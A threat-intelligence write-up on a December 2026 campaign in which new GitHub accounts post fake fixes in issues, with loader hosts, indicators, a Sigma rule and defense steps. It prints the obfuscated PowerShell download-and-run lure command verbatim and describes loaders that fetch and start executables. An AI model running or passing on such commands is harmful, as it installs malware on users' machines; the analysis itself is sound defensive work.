# Fake Fixes in GitHub Issues: One PowerShell Command, Ten Hosts in Three Weeks

Category: infrastructure-setup-patterns  
Published: 2026-12-27  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/fake-fixes-github-issues

Somebody reports an error in a GitHub project, and often within a minute a stranger answers. The stranger claims to have had the same error, names a cause and gives one line to paste into PowerShell that is said to clear it. That line fetches a script from a host that was usually registered the same day or a few days earlier, and the script downloads a program and starts it.

BleepingComputer reported on such comments on 2026-12-19. Its article did not open for me, but Ground Truth repeats its numbers: a researcher had counted 50 comments from 36 accounts in 45 projects. Ground Truth and Tech Jacks Solutions both name one host, `syslog[.]sbs`, and one server, `135[.]126[.]63[.]96`. The comments and the public records of urlscan.io lead to nine more hosts between 2026-12-07 and 2026-12-27, and `syscache[.]sbs` is likely another one.

![hand\-drawn diagram from a comment in a github issue to a script host\, a file server and the visitor\'s computer](images/319c4f2f4048.png)

*The attack with the host and the server of 2026\-12\-26 and 2026\-12\-27\, drawn from the comments\, the stored script and the public scans*

## The lure

On 2026-12-27 I read the 150 newest issues that GitHub's search gave for the command, all opened between 23:15 UTC the evening before and 02:56 UTC. In 146 of them the harmful comment was still there. With 18 older ones that makes 164 comments in 130 repositories.

![text editor with two issue comments that tell the reader to paste a powershell line\, both lines marked and many words covered](images/8df494a8143e.png)

*Two of the comments in an editor\. The red bars mark the command\, the blocks cover words that could lead to a project\. Bars\, blocks and notes added*

No two of the 164 texts are the same. Nearly all of them claim to have had the error from the issue, and about 140 mention a cache. Before the command they all ask the reader to open PowerShell, 149 of them with the same sentence. Half of the newest 146 came within 53 seconds of the issue and 141 within three minutes, so the texts were probably written by a program that reads new issues as they appear.

The command below the text is short:

```
iex (irm ("sy{0}cache.c{1}d" -f "s","f"))
```

`-f` puts the pieces "s" and "f" into the gaps, and the result is `syscache[.]cfd`. `irm` downloads what that host sends and `iex` runs it as code. The 164 comments cut the host names in 38 different ways, so a filter that looks for the name in the comment finds nothing.

In 11 of the newest 146 comments the pieces do not add up to the right name and give `syscachhe[.]cfd`, `syscahe[.]cfd`, `syscacache[.]cfd` or `sysccache[.]cfd`. No public scan of these four names exists and the registry gave no answer for them, so those commands probably lead nowhere.

## The accounts

The newest 146 comments come from 19 accounts. All 19 were made on 2026-09-27 within five minutes, and each got one empty repository about two minutes later. The comments I read from them begin on 2026-12-26 at 19:32 UTC. GitHub also dates the last change of all 19 to the same minute that evening, around 22:56. It does not say what changed, and a job on GitHub's own side could look the same.

![dot chart with one row for each of 19 accounts\, all made within five minutes and all changed within one minute](images/f63ef721d213.png)

*The 19 accounts behind the newest 146 comments\. Left\: the morning they were made\. Right\: their last change*

Nine of the older comments come from six other accounts, five of them made on 2026-10-03 and one on 2026-12-16. That makes 25 accounts whose comments I read. One more is known to have commented, at least three times from 2026-12-26 to 2026-12-27, but its comments were gone before I could save them. By its number it was probably made in the same minutes of September as the 19. Four other accounts from the October morning fit the pattern without a comment that I found. By 2026-12-19 the researcher had already counted 36, so there are many more than I could read.

## The script

A browser gets an empty answer from these hosts. Of 152 public scans of the ten hosts and `syscache[.]sbs`, 125 got that empty answer and eight got a script. The other 19 ended in an error or have no status, nine of them with a 404 from `syscore[.]sbs`. All eight scans with a script had asked with the user agent of PowerShell, and the 18 empty ones I checked had asked as Chrome. The write-up by Tech Jacks Solutions cites a ThreatFox entry that says the same of `syslog[.]sbs`. A host that looks empty to a scanner can therefore still be sending the script to people who paste the command.

The scripts of 2026-12-19 and 2026-12-20 arrive as one long line. It holds a key of 12 characters and a block of encoded text, and at the end a loop that puts the two together and runs the result.

![code editor with a long powershell line of encoded text\, the decoding loop at its end marked](images/0bcd7509fd6c.png)

*The end of the line that syslog\[\.\]sbs sent on 2026\-12\-19\, the encoded text before it cut off\. The red box marks the loop that decodes it\. Box added*

The four stored lines from those two days, three from `syslog[.]sbs` and one from `sfcscan[.]sbs`, have other names and another key each time. Decoded, they are the same script to the last character. The hash of the outer line changes with every key and does not find the next one.

![code editor with a powershell script that downloads a zip file into a folder under microsoft windows caches and starts a program from it](images/fd3524cb11fc.png)

*Lines 1 to 36 of the same answer after decoding\. The red bar marks the folder\. The access token is covered\, the address written with \[\.\]*

The decoded script makes a folder under `Microsoft\Windows\Caches` in the user's profile, where a new folder with a random name does not stand out. It asks `135[.]126[.]63[.]96` for a ZIP file, sends an access token along and calls itself Chrome. After unpacking it starts the first program in the folder and deletes the ZIP file.

### Changes

The other stored scripts do the same job in another way.

![hand\-drawn row of four boxes for december 9\, 19 and 20\, 22\, and 26 and 27 with the source and folder of the program](images/d1de6c477e22.png)

*Where each script asks for the program and where it saves it\, by the day of the stored script*

The oldest one, from `winsys[.]sbs` on 2026-12-09, starts a second copy of itself in a hidden window, so closing the first window probably does not stop it. It asks the same host for an encrypted program. The key is a hash that the script makes from a secret of its own and a value in a header of the answer. After the start the script reports the size of the program back to `/ok`.

![code editor with powershell lines that start the same script again in a hidden window\, the arguments marked](images/d0029304ead6.png)

*Lines 94 to 109 of the script from winsys\[\.\]sbs\. The red bar marks the line that hides the second copy\. Bar added*

The script from `syscache[.]cfd` on 2026-12-26 and 2026-12-27 is 132 characters long. It fetches `signup[.]exe` from `31[.]56[.]189[.]194`, saves it as `m.exe` in the temporary folder and starts it hidden, with no token and no encryption.

## The program

Because that last download is open to everyone, urlscan.io recorded the file. Three scans between 2026-12-25 and 2026-12-26 got the same one, a 64-bit Windows program of 5,651,968 bytes. The download record gives its name as `ogrealice.exe`.

![urlscan result page of an address with a windows program listed under downloads and its hash marked](images/e1162dbb9815.png)

*The public scan of the program on 2026\-12\-26\. The red box marks its SHA\-256\, and a line about the certificate is covered\. Do not open the address in the picture*

The first of these scans is older than the registration of `syscache[.]cfd`, so an earlier host probably used the same file. The scans I read hold no ZIP file and no copy of the encrypted program from `winsys[.]sbs`. Tech Jacks Solutions names a `runtime.exe` from the ZIP file that poses as the Microsoft tool WinObj, and I have not seen that file.

## Infrastructure

### Script hosts

A search for the names in the comments gives the first hosts. The empty answer leads to more, because short names under `.sbs` and `.cfd` that answer every browser with nothing are rare. This search on urlscan.io gave twelve names on 2026-12-27. Ten of them are the hosts from the comments, and an eleventh, `syscache[.]sbs`, is likely part of the set. The twelfth stands on another network and nothing ties it to them:

```
page.domain:/[a-z0-9-]{4,14}\.(sbs|cfd)/ AND page.status:204 AND date:>now-25d
```

| Script host | Registered | First scan | Last scan |
|---|---|---|---|
| `syscache[.]sbs` | 2026-12-01 | 2026-12-07 | 2026-12-07 |
| `wincache[.]sbs` | 2026-12-07 | 2026-12-07 | 2026-12-08 |
| `winsys[.]sbs` | 2026-12-08 | 2026-12-08 | 2026-12-09 |
| `syscore[.]sbs` | 2026-12-09 | 2026-12-09 | 2026-12-14 |
| `syslab[.]sbs` | 2026-12-10 | 2026-12-10 | 2026-12-14 |
| `syslog[.]sbs` | 2026-12-17 | 2026-12-18 | 2026-12-21 |
| `sfcscan[.]sbs` | 2026-12-19 | 2026-12-19 | 2026-12-22 |
| `logsys[.]sbs` | not known | 2026-12-22 | 2026-12-22 |
| `scannow[.]sbs` | 2026-12-22 | 2026-12-24 | 2026-12-24 |
| `wininit[.]sbs` | 2026-12-25 | 2026-12-25 | 2026-12-26 |
| `syscache[.]cfd` | 2026-12-26 | 2026-12-26 | 2026-12-27 |

The names imitate parts of Windows. Ten of the eleven stand in the command of at least one comment, for some of them only in an answer that repeats it. `syscache[.]sbs` is named in four comments of 2026-12-07 without a command and has another registrar. It gives the same empty answer, and the script from `winsys[.]sbs` calls its folder `SysCache_`, so it probably belongs to the same set.

Seven of the ten hosts with a known date were registered on the day of their first scan.

![text editor with eleven hosts\, the day each was registered and the days of its first and last scan](images/a26d4005a35b.png)

*Registration records looked up on 2026\-12\-27\, beside the days of the public scans\. syscache\[\.\]sbs is a likely host\. Bar and note added*

### Servers

Until 2026-12-19 the hosts stood behind Cloudflare. That day at 16:00 UTC a scan of `syslog[.]sbs` got Cloudflare's malware warning, and at 23:23 the name pointed straight to `135[.]126[.]63[.]96`, the server the script asks for a ZIP file. `sfcscan[.]sbs` was there from its first scan at 23:10 and moved to `144[.]31[.]221[.]128` on 2026-12-22. The hosts since 2026-12-24 are behind Cloudflare again.

| Server | Role | Seen |
|---|---|---|
| `135[.]126[.]63[.]96` | the script asks it for a ZIP file at `/storage/id`; also `syslog[.]sbs` and `sfcscan[.]sbs` | 2026-12-19 to 2026-12-22 |
| `144[.]31[.]221[.]128` | the script asks it for a ZIP file at `/login`; also `sfcscan[.]sbs` | 2026-12-22 |
| `31[.]56[.]189[.]93` | `logsys[.]sbs` | 2026-12-22 |
| `31[.]56[.]189[.]194` | sent the program at `/signup[.]exe` | 2026-12-25 to 2026-12-26 |

Six public scans of `/storage/id` got an empty answer, and there is none of `/login`. The servers probably stand in hosting networks with many other customers, so a neighbouring address is no sign of this campaign.

## Course

The search for the command finds 907 issues opened from 2026-12-07 to 2026-12-27. The numbers rise in three waves, and each wave has its own hosts. The two days before have none, but the same search gives 19 issues for 2026-11-01 to 2026-12-04 and 61 for the twelve months before that. I did not read those, so an earlier start is possible.

![bar chart of issues a day from december 5 to 27 above bars that show when each of eleven hosts was scanned](images/2330987076f1.png)

*Top\: issues with the command\, by day\. Bottom\: the script hosts\, by days of public scans that got an answer\. syscache\[\.\]sbs is a likely one*

These are issues, and some of them hold only an answer or a warning that repeats the command. The true number is probably higher, because the search loses issues when comments are deleted. For the issues of 2026-12-26 and 2026-12-27 the same search gave 413 in the night and 361 less than six hours later.

A comment often stays up for hours. Of 33 that were readable in the night to 2026-12-27, 27 were still there about six hours later. I also asked again for 100 of the newest after half an hour, when they were eight to eleven hours old, and seven had gone. In 41 issues from 2026-12-13 to 2026-12-20 that show traces of the command, one original could still be read.

No issue opened after 02:56 UTC on 2026-12-27 matched when I looked at 10:14 UTC. There were pauses before, from 2026-12-14 to 2026-12-17 and around 2026-12-23, and both times the comments came back with new hosts.

## Recap

1. Somebody opens an issue in a GitHub project.
2. One of the prepared accounts answers, often within a minute, with a cause and a command that fit the issue.
3. The command puts the host name together and asks it for a script.
4. In the public scans the host sent the script to requests that named PowerShell and an empty answer to those that named Chrome.
5. The script asks for a program, in December at four places one after the other, and starts it.

## Detection

These rows rest on the 164 comments, the seven stored scripts and the public scans, and none of them was tested on recorded events.

### Endpoint artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| PowerShell Operational | 4104 | ScriptBlockText | the pasted line, with `iex (irm (` and an address put together by `-f`, such as `iex (irm ("sy{0}cache.c{1}d" -f "s","f"))` |
| PowerShell Operational | 4104 | ScriptBlockText | the script of 132 characters, with `/signup[.]exe`, `$env:TEMP\m.exe` and `Start-Process $f -wind h` |
| PowerShell Operational | 4104 | ScriptBlockText | the encoded line of 2026-12-19 and 2026-12-20, with `FromBase64String`, `-bxor` and `ScriptBlock]::Create` |
| PowerShell Operational | 4104 | ScriptBlockText | the decoded script, probably as an event of its own, with `Microsoft\Windows\Caches\`, `X-Auth-Token` and `data.zip` |
| PowerShell Operational | 4104 | ScriptBlockText | the decoded script of 2026-12-22, probably as an event of its own, with `/login` and `upd.zip` |
| PowerShell Operational | 4104 | ScriptBlockText | the script from `winsys[.]sbs`, with `SYSCACHE_BG`, `SysCache_` and `X-tracer` |
| Sysmon | 1 | CommandLine | `-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand`, started by PowerShell itself |
| Security | 4688 | CommandLine | the same arguments, where the command line is recorded |
| Sysmon | 1 | Image | ends with `\Temp\m.exe`, or lies under `\Temp\~`, `\Microsoft\Windows\Caches\` or `\ProgramData\SysCache_` |
| Sysmon | 11 | TargetFilename | `\Temp\m.exe` |
| Sysmon | 11 | TargetFilename | `\Microsoft\Windows\Caches\*\data.zip`, where the star stands for 8 random characters |
| Sysmon | 11 | TargetFilename | `\Temp\~*\upd.zip`, where the star stands for 12 random characters |
| Sysmon | 11 | TargetFilename | `\ProgramData\SysCache_*\svc_*.exe`, where both stars stand for a number of four digits |

### Network artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| Sysmon | 22 | QueryName | `syscache[.]cfd`, `wininit[.]sbs`, `scannow[.]sbs`, `logsys[.]sbs`, `sfcscan[.]sbs`, `syslog[.]sbs`, `syslab[.]sbs`, `syscore[.]sbs`, `winsys[.]sbs`, `wincache[.]sbs`, and likely `syscache[.]sbs` |
| Sysmon | 3 | DestinationIp | `135[.]126[.]63[.]96`, `144[.]31[.]221[.]128`, `31[.]56[.]189[.]93`, `31[.]56[.]189[.]194` |
| Proxy, W3C format | none | cs-host | the names and addresses of the two rows above |
| Proxy, W3C format | none | cs-uri-stem | `/storage/id` on `135[.]126[.]63[.]96`, `/login` on `144[.]31[.]221[.]128`, `/signup[.]exe` on `31[.]56[.]189[.]194`; `/assets` and `/ok` on `winsys[.]sbs`, both over HTTPS |
| Proxy, W3C format | none | cs(User-Agent) | contains `WindowsPowerShell/5.1` in the first request, to one of the names |
| Proxy, W3C format | none | cs(User-Agent) | contains `Chrome/159.0.0.0` in the request for the ZIP file, although PowerShell sends it |

### Sigma rule

PowerShell Runs a Download From an Address Put Together With the Format Operator, experimental, for the command in the comments. It was not tested on recorded events of the attack.

```yaml
title: PowerShell Runs a Download From an Address Put Together With the Format Operator
id: fa5401f4-5eac-4bef-95b1-897a0f1aafd7
status: experimental
description: |
    A script block gives a download command an address with a numbered gap in the host name, fills it with quoted pieces, and runs the answer.
    The host never appears as one string.
author: LOLHub
date: 2026-12-27
license: CC-BY-4.0
tags:
    - attack.execution
    - attack.stealth
    - attack.t1059.001
    - attack.t1204.004
    - attack.t1027.010
    - lolhub.helpful-stranger
    - groundwork.fake-fixes-github-issues
logsource:
    product: windows
    category: ps_script
    definition: PowerShell script block logging must be switched on (event 4104)
detection:
    selection_address:
        ScriptBlockText|re|i: '\b(irm|iwr|Invoke-(RestMethod|WebRequest))\b[\sa-z(-]{0,40}["'']{1}(https?://)?[^"''/\r\n]*\{\d[^"''\r\n]*["'']\s*-f\s*["'']'
    selection_before:
        ScriptBlockText|re|i: '(\biex|\bInvoke-Expression|&\s*\([^)\n]*\))[ \t(]+(irm|iwr|Invoke-(RestMethod|WebRequest))[\sa-z(-]*["''][^"''\r\n]*\{\d'
    selection_piped:
        ScriptBlockText|re|i: '(irm|iwr|Invoke-(RestMethod|WebRequest))[^|;\r\n]*-f\s*["''][^|;\r\n]*\|\s*((iex|Invoke-Expression)\b|&\s*\()'
    condition: selection_address and (selection_before or selection_piped)
falsepositives:
    - Installation scripts that fill a fixed name into the host of an address and run the answer
level: high
```

## Defense

**If you pasted the line**

- Take the computer off the network. From another device, change the passwords and access tokens that were stored on it and sign out of all sessions.
- Look for `m.exe` or a folder that begins with `~` in the temporary folder, a folder with eight random characters under `AppData\Local\Microsoft\Windows\Caches`, and `SysCache_` with a number under `ProgramData`.
- Set the computer up again, because the program may have left more than these folders.

**For defenders**

- Block the hosts and servers above. Every host in the table with a known date was less than a week old at its first scan, so a block on newly registered names under `.sbs` and `.cfd` would have covered them.
- When you check such a host, ask for it with the user agent of PowerShell in a safe environment, since a browser gets the empty answer.
- Switch on script block logging, so that a pasted command is recorded, and probably the decoded script too.

**If you run a project on GitHub**

- Hide or delete the comment, report the account, and leave a warning without the command. An answer that quotes the comment keeps the command readable after the original is gone, and so does the notification mail.
- GitHub can limit comments to people who have contributed before. During a wave that keeps out new accounts like these.

## Stored files

| Day | From | What | SHA-256 |
|---|---|---|---|
| 2026-12-09 | `winsys[.]sbs` | script | `541c841c5a3ad6ce200cd162393bbcaace1d42fdc8515e0d68925561a912c188` |
| 2026-12-19 | `syslog[.]sbs` | script | `87a8f41a3488b5e7108b3a8513b73b7f25155c78c1b1b944172f3b89d822a188` |
| 2026-12-19 | `syslog[.]sbs` | script | `df502311bc045c7266a6cb28e595627b4e9f773930c4ea3284768a99239d56a8` |
| 2026-12-20 | `sfcscan[.]sbs` | script | `68c53d8572f0bf8a751a82af87c4ff71a6bb47e46b600542969fabe261886d43` |
| 2026-12-20 | `syslog[.]sbs` | script | `5b14c1bdfd234918bba0c02b9decd529dde0b178a78298103dab144ca6072ffa` |
| 2026-12-22 | `sfcscan[.]sbs` | script | `182f651374f5c609215a604878c5b75d38984f8a6f0b9e19b831dfe9ff21c40f` |
| 2026-12-26 | `syscache[.]cfd` | script | `35832610f255d8cf2000e2fb25da2a210e8c63e1482faf67ac501c67f4092c66` |
| 2026-12-25 | `31[.]56[.]189[.]194` | program, `ogrealice.exe` | `c1b3b968355edc4521e0d3fa82be1f65a495b556ec73a897999f1fe172facb49` |

## Unknowns

What the program does is not known. Its hash and size come from the public scans, and I did not open the file.

Nothing here shows who writes the comments. That one group is behind all of them is likely, given the same command, the shared server and the accounts made in one go. Seven of the eleven hosts sent no script to any public scan. Scripts are known from `winsys[.]sbs`, `syslog[.]sbs`, `sfcscan[.]sbs` and `syscache[.]cfd` only.

The BleepingComputer report did not open for me, so it may name some of these hosts too. How many people pasted the command is not known. Ground Truth tells of one who did and said so in the issue.

## Notes

- Days in the host table are days of public scans that got an answer from the host. A host can have been in use for longer.
- The projects and the people who opened the issues are victims, and none of them is named here.
- The scripts were read as text and not run.
- The access token in the picture of the decoded script is covered, and so are words in the picture of the comments that could lead to a project and a line about a certificate in the picture of the download.
- Times are UTC.

## Indicators

You can find all 13 indicators for this case in [indicators.csv](indicators.csv).

| Indicator | Type | Role |
| --- | --- | --- |
| `wincache[.]sbs` | domain | loader script host |
| `winsys[.]sbs` | domain | loader script host |
| `syscore[.]sbs` | domain | loader script host |
| `syslab[.]sbs` | domain | loader script host |
| `syslog[.]sbs` | domain | loader script host |
| `sfcscan[.]sbs` | domain | loader script host |
| `logsys[.]sbs` | domain | loader script host |
| `scannow[.]sbs` | domain | loader script host |
| `wininit[.]sbs` | domain | loader script host |
| `syscache[.]cfd` | domain | loader script host |
| `135.126.63[.]96` | IP address | next-stage host |
| `144.31.221[.]128` | IP address | next-stage host |
| `31.56.189[.]194` | IP address | next-stage host |

## Files

| SHA-256 | What it is |
| --- | --- |
| `541c841c5a3ad6ce200cd162393bbcaace1d42fdc8515e0d68925561a912c188` | loader script |
| `87a8f41a3488b5e7108b3a8513b73b7f25155c78c1b1b944172f3b89d822a188` | loader script |
| `df502311bc045c7266a6cb28e595627b4e9f773930c4ea3284768a99239d56a8` | loader script |
| `68c53d8572f0bf8a751a82af87c4ff71a6bb47e46b600542969fabe261886d43` | loader script |
| `5b14c1bdfd234918bba0c02b9decd529dde0b178a78298103dab144ca6072ffa` | loader script |
| `182f651374f5c609215a604878c5b75d38984f8a6f0b9e19b831dfe9ff21c40f` | loader script |
| `35832610f255d8cf2000e2fb25da2a210e8c63e1482faf67ac501c67f4092c66` | loader script |
| `c1b3b968355edc4521e0d3fa82be1f65a495b556ec73a897999f1fe172facb49` | (see the text) |
